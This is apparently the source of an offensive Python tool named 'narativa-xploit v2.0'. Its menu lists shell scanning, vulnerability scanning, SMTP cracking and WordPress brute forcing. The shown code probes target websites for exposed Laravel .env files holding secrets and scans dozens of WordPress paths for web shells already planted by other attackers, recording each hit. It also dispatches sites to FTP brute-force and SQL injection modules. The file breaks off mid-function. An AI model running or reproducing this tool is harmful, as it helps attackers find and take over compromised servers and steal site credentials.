										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⡟⠀⠀⠀⠸⣿⣿⣿⠀⠀⠀⢻⣿⣿⣿⠀⠀⠀⢻⣿⣿⡆⠹⢿⣿⣿⣶⣶⣾⣿⣿⣿⣿⠋⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⣿⡿⠁⠀⠀⠀⠀⢿⣿⣿⡆⠀⠀⠸⣿⣿⣿⡄⠀⠀⠀⢿⣿⣿⠀⠀⠙⠛⠿⠿⠿⠛⠋⢸⣿⠀⠀
										⠀⠀⠀⠀⠀⠀⣠⣴⣿⣿⡿⠛⠁⠀⠀⠀⠀⠀⠘⣿⣿⣿⠀⠀⠀⣿⣿⣿⡇⠀⠀⠀⢸⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⠀⠀
										⠀⠀⠀⢠⣶⣿⣿⠿⠋⠁⠒⠛⢻⣷⠀⠀⠀⠀⠀⢹⣿⣿⡇⠀⣠⣿⣿⣿⢃⣴⣿⠟⠛⢿⣿⣿⡄⠀⠀⠀⠀⠀⠀⢠⣿⣿⠀⠀
										⠀⠀⢰⣿⣿⠟⠁⠀⠀⠀⠀⢀⣾⡟⠀⠀⠀⠀⠀⠘⣿⣿⣧⣾⣿⣿⠟⠁⣾⣿⡇⠀⠀⠘⢿⣿⣿⣦⡀⠀⠀⣀⣴⣿⣿⠃⠀⠀
										⠀⠀⣿⣿⡇⠀⠀⢀⡄⠀⢠⣿⣿⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⠟⠁⠀⠀⢿⣿⣇⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⡿⠟⠁⠀⠀⠀
										⠀⠀⠹⣿⣷⣄⣀⣼⡇⠀⢸⣿⣿⡀⠀⠀⠀⠀⣠⣿⣿⣿⡿⠋⠀⠀⠀⠀⢸⣿⣿⡀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠁⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠈⠛⠛⠛⠋⠀⠀⠀⢻⣿⣿⣶⣶⣶⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠛⠛⠛⠛⠉⣿⣿⣿⡀⠀⠀⠀⠀⠀⠀⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣷⣄⣀⠀⢀⣀⣴⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
										⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
 ███╗   ██╗ █████╗ ██████╗  █████╗ ████████╗██╗██╗   ██╗ █████╗
 ████╗  ██║██╔══██╗██╔══██╗██╔══██╗╚══██╔══╝██║██║   ██║██╔══██╗
 ██╔██╗ ██║███████║██████╔╝███████║   ██║   ██║██║   ██║███████║
 ██║╚██╗██║██╔══██║██╔══██╗██╔══██║   ██║   ██║╚██╗ ██╔╝██╔══██║
 ██║ ╚████║██║  ██║██║  ██║██║  ██║   ██║   ██║ ╚████╔╝ ██║  ██║
 ╚═╝  ╚═══╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═══╝  ╚═╝  ╚═╝
         ╦ ╦██████╗ ██╗      ██████╗ ██╗████████╗
         ╔╩╦╝██╔══██╗██║     ██╔═══██╗██║╚══██╔══╝
          ╚═╝██████╔╝██║     ██║   ██║██║   ██║
         ╔═╗ ██╔═══╝ ██║     ██║   ██║██║   ██║
         ╩ ╚╝██║     ███████╗╚██████╔╝██║   ██║
            ╚═╝     ╚══════╝ ╚═════╝ ╚═╝   ╚═╝

	{reset}ahh he is author of this script {green}@Seven7DeadlySin {reset}xD
	{reset}script version {red}narativa-xploit v2.0

	{reset}. . . . . [{yellow}@Seven7DeadlySin{reset}] . . . . .

	{reset}[{yellow}1{reset}]. {mag}Shell Scanner
	{reset}[{yellow}2{reset}]. {mag}Vulnerability Scanner {reset}({fg}BETA{reset})
	{reset}[{yellow}3{reset}]. {mag}Combo Smtp Cracker 
	{reset}[{yellow}4{reset}]. {mag}Wp Private Brute Force 
	{reset}[{yellow}5{reset}]. {mag}Extract Domain From Logs {reset}({fg}High Domain{reset})
"""

def envget(target):
    try:
        dict = ['../.env', '../../.env', '../../../.env', 'vendor/.env ', 'lib/.env ', 'lab/.env  ', 'cronlab/.env', 'cron/.env', 'core/.env', 'core/app/.env', 'core/Database/.env ', 'database/.env ', 'system/.env', 'config/.env ', 'assets/.env ', 'fileweb/.env', 'l53/.env', 'club/.env', 'app/.env ', 'apps/.env', 'uploads/.env ', 'sitemaps/.env ', 'site/.env ', 'admin/.env ', 'web/.env ', 'public/.env ', 'resources/.env', 'sistema/.env', 'en/.env ', 'tools/.env', 'clientes/.env', 'clientes/laravel_inbox/.env', 'clientes/laravel/.env', 'v1/.env ', 'administrator/.env ', 'laravel/.env', 'website/.env', 'api/.env', 'vendor/.env', 'local/.env', 'web/.env', 'home/.env', 'main/.env', 'pemerintah/.env', 'api2/.env', 'api3/.env', 'webs/.env', 'asset/.env']
        userAgent = {
            'User-Agent' : 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.85 Safari/537.36' # you can change this if you have connection issue or maybe they block you user agent
        }
        for x in range(0, len(dict)):
                r  = requests.get(f"{target}/{dict[x]}", headers=userAgent, timeout=30)
                if r.status_code == 200 and "APP_KEY=" in r.text:
                    print(Fore.GREEN + "[+] => " + Style.RESET_ALL + f"{target}/{dict[x]}")
                    with open("results.txt", "a") as ap:
                        ap.write(f"{target}/{dict[x]}")
                        ap.writelines("\n")
                    break
    except:
        pass
    print(f'{fr} -| skipping  {target}')
    
def TestScan(site, i):
    try:
        if 'YES' in str(i):
            vulnerable(site, i[2])
        else:
            notvuln(site)
    except:
        notvuln(site)
       
def scan_website(site):
    try:
        Check_CMs = cms.DetectCMS(site)
        
        if Check_CMs == 'wordpress':
            FTPBruteForce.Exploit(site)
            pass            
        elif Check_CMs == 'joomla':
            pass
        elif Check_CMs == 'drupal':
            pass
        elif Check_CMs == 'opencart':
            pass
        elif Check_CMs == 'oscommerce':
            pass
        elif Check_CMs == 'vBulletin':
            pass
        elif Check_CMs == 'prestashop':
            pass
        elif Check_CMs == 'unknown':
            i = env.Exploit(site)
            TestScan(site, i)
            i = Sqli.Exploit(site)
            TestScan(site, i)
        elif Check_CMs == 'deadTarget':
            timeoutweb(site)
        
    except Exception as e:
        print(f' -| Error: {fr}{e}')

def shellscanner(url):
    try:
        checkkrocotessatu(url)
        checkkrocotesdua(url)
        checkkrocotestiga(url)
        checkkrocotesempat(url)
        checkkroco(url)
        checkkrocodua(url)
        checkkrocotiga(url)
        checkkrocoempat(url)
        checkkrocolima(url)
        checkkrocoenam(url)
        checkkrocotujuh(url)
        checkkrocodelapan(url)
        checkkrocosembilan(url)
        checkkrocosepuluh(url)
        checkkrocosebelas(url)
        checkkrocoduabelas(url)
        checkkrocotigabelas(url)
        checkkrocoempatbelas(url)
        chectiny(url)
        checkabout(url)
        checkrandom(url)
        checkrandom1(url)
        gaskan(url)
        checkthemes(url)
        lastgbac(url)
        lastgbac1(url)
        checkWso(url)
        marijuana(url)
        shells(url)
    except Exception as e:
        print(f' -| Error: {fr}{e}')


def clear(urls):
    domain_set = set()
    domain_regex = re.compile(r'https?://(www\.)?([^\/]+)')
    for url in urls:
        if url.strip():
            url_without_www = url.replace("www.", "")
            match = domain_regex.match(url_without_www)
            if match:
                domain_set.add(match.group(2))
            elif 'www.' in url:
                domain_set.add(url.replace("www.", ""))
            else:
                domain_set.add(url)

    unique_domains = list(domain_set)
    return unique_domains

def format_size(size):
    for unit in ['bytes', 'KB', 'MB', 'GB', 'TB']:
        if size < 1024:
            return f"{size:.2f} {unit}"
        size /= 1024

def dapatinfofile(file_path):
    if os.path.isfile(file_path):
        formatted_size = format_size(os.path.getsize(file_path))
        line_count = 0
        with open(file_path, 'r') as file:
            for line in file:
                line_count += 1
        
        return f"{file_path} | {formatted_size} | {line_count} lines\n"
    else:
        print(f"File '{file_path}' tidak ditemukan.")

def checkkrocotessatu(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)
 
        check = requests.get(url_http + '/filefuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/filefuns.php\n')
            
        check = requests.get(url_http + '/qinfofuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/qinfofuns.php\n')
            
        check = requests.get(url_http + '/tempfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/tempfuns.php\n')
            
        check = requests.get(url_http + '/comdofuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/comdofuns.php\n')
            
        check = requests.get(url_http + '/userfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/userfuns.php\n')
            
        check = requests.get(url_http + '/hinfofuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/hinfofuns.php\n')
            
        check = requests.get(url_http + '/onclickfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/onclickfuns.php\n')
            
        check = requests.get(url_http + '/chtmlfuns.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '-rw-r--r--' in check.text or 'Doc Root:' in check.text or '<title>Uploader Sp3Ctra</title>' in check.text or '<title>-= Team Anon Force =-</title>' in check.text:
            succesfuns(url_http)
            open('results/funs.txt', 'a').write(url_http + '/chtmlfuns.php\n')

        check = requests.get(url_http + '/bugz.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if '<pre align=center><form method=post>Password' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/bugz.php\n')

        check = requests.get(url_http + '/makeasmtp.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Web based File Manager in PHP' in check.text or 'File Manager in PHP' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/makeasmtp.php\n')
        
        check = requests.get(url_http + '/wp-mini.php', headers=code_shell.headers, allow_redirects=True, verify=False, timeout=15)
        if 'Upload File : <input type="file" name="file"' in check.text:
            succesmini(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-mini.php\n')
              
        check = requests.get(url_http + '/wp-includes/sitemaps/providers/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-includes/sitemaps/providers/mariju.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/colors/coffee/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-admin/css/colors/coffee/mariju.php\n')
            
        check = requests.get(url_http + '/cgi-bin/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/cgi-bin/mariju.php\n')
            
        check = requests.get(url_http + '/wp-includes/IXR/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-includes/IXR/mariju.php\n')
            
        check = requests.get(url_http + '/.well-known/acme-challenge/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/.well-known/acme-challenge/mariju.php\n')
            
        check = requests.get(url_http + '/images/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/images/mariju.php\n')
            
        check = requests.get(url_http + '/wp-includes/php-compat/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-includes/php-compat/mariju.php\n')
            
        check = requests.get(url_http + '/wp-admin/maint/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-admin/maint/mariju.php\n')
            
        check = requests.get(url_http + '/wp-includes/ID3/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-includes/ID3/mariju.php\n')
            
        check = requests.get(url_http + '/wp-admin/includes/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-admin/includes/mariju.php\n')
                   
    except Exception as e:
        failed(url_http)

def checkkrocotesdua(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)
        
        check = requests.get(url_http + '/.well-known/pki-validation/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/.well-known/pki-validation/mariju.php\n')
            
        check = requests.get(url_http + '/wp-includes/customize/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-includes/customize/mariju.php\n')
            
        check = requests.get(url_http + '/wp-admin/network/mariju.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if '/0x5a455553.github.io/MARIJUANA/icon.png' in check.text:
            succesmar(url_http)
            open('results/MARIJUANA.txt', 'a').write(url_http + '/wp-admin/network/mariju.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/wp-help/admin/wp-fclass.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or '#block-css#' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/plugins/wp-help/admin/wp-fclass.php\n')
    
        check = requests.get(url_http + '/wp-content/plugins/wp-help/index.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or '#block-css#' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/plugins/wp-help/index.php\n')
    
        check = requests.get(url_http + '/wp-content/themes/travel/issue.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or '#block-css#' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/themes/travel/issue.php\n')
    
        check = requests.get(url_http + '/wp-content/updraft/themes.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or '#block-css#' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/updraft/themes.php\n')
        
        check = requests.get(url_http + '/wp-content/themes/hideo/network.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'Uname:' in check.text or '-rw-r--r--' in check.text or '#block-css#' in check.text:
            succescss(url_http)
            open('results/css.txt', 'a').write(url_http + '/wp-content/themes/hideo/network.php\n')
    
        check = requests.get(url_http + '/wp-admin/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-admin/wp-apxupx.php?apx=upx\n')
    
        check = requests.get(url_http + '/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-apxupx.php?apx=upx\n')
    
        check = requests.get(url_http + '/wp-content/plugins/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/wp-apxupx.php?apx=upx\n')
    
        check = requests.get(url_http + '/wp-content/uploads/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/uploads/wp-apxupx.php?apx=upx\n')  

        check = requests.get(url_http + '/wp-content/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/wp-apxupx.php?apx=upx\n')
    
        check = requests.get(url_http + '/wp-includes/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-includes/wp-apxupx.php?apx=upx\n')
    
        check = requests.get(url_http + '/wp-includes/wp-apxupx.php?apx=upx', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if 'name="apx"' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-includes/wp-apxupx.php?apx=upx\n')
            
            check = requests.get(url_http + '/.well-known/acme-challenge/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/.well-known/acme-challenge/atomlib.php\n')
            
        check = requests.get(url_http + '/.well-known/pki-validation/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/.well-known/pki-validation/atomlib.php\n')
                        
        check = requests.get(url_http + '/images/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/images/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-admin/css/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/colors/blue/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/includes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-admin/includes/atomlib.php\n')
            
    except Exception as e:
        failed(url_http)

def checkkrocotestiga(url):
    try:
        url_http = 'http://' + code_shell.url_domain(url)
            
        check = requests.get(url_http + '/wp-admin/maint/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-admin/maint/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/languages/themes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-content/languages/themes/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-content/plugins/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/themes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or "x3x3x3x_5h3ll" in check.text:
            succesx3x3(url_http)
            open('results/x3x3x3x_5h3ll.txt', 'a').write(url_http + '/wp-content/themes/atomlib.php\n')
            
        check = requests.get(url_http + '/.well-known/acme-challenge/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/.well-known/acme-challenge/atomlib.php\n')
            
        check = requests.get(url_http + '/.well-known/pki-validation/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/.well-known/pki-validation/atomlib.php\n')
            
        check = requests.get(url_http + '/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/atomlib.php\n')
            
        check = requests.get(url_http + '/images/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/images/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-admin/css/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/css/colors/blue/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-admin/css/colors/blue/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/includes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-admin/includes/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-admin/maint/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-admin/maint/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/languages/themes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/languages/themes/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/plugins/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/plugins/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-content/themes/atomlib.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or '<img src="https://github.com/fluidicon.png" width="30" height="30" alt="">' in check.text or 'Uname:' in check.text:
            succesrandom(url_http)
            open('results/random.txt', 'a').write(url_http + '/wp-content/themes/atomlib.php\n')
            
        check = requests.get(url_http + '/wp-includes/certificates/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-includes/certificates/plugins.php\n')
            
        check = requests.get(url_http + '/wp-admin/user/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/wp-admin/user/plugins.php\n')
            
        check = requests.get(url_http + '/.well-known/acme-challenge/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
        if "//0x5a455553.github.io/MARIJUANA/icon.png" in check.text or '-rw-r--r--' in check.text or 'Uname:' in check.text:
            succeswso(url_http)
            open('results/wso.txt', 'a').write(url_http + '/.well-known/acme-challenge/plugins.php\n')
            
        check = requests.get(url_http + '/wp-includes/customize/plugins.php', headers=code_shell.headers, allow_redirects=True, timeout=15)
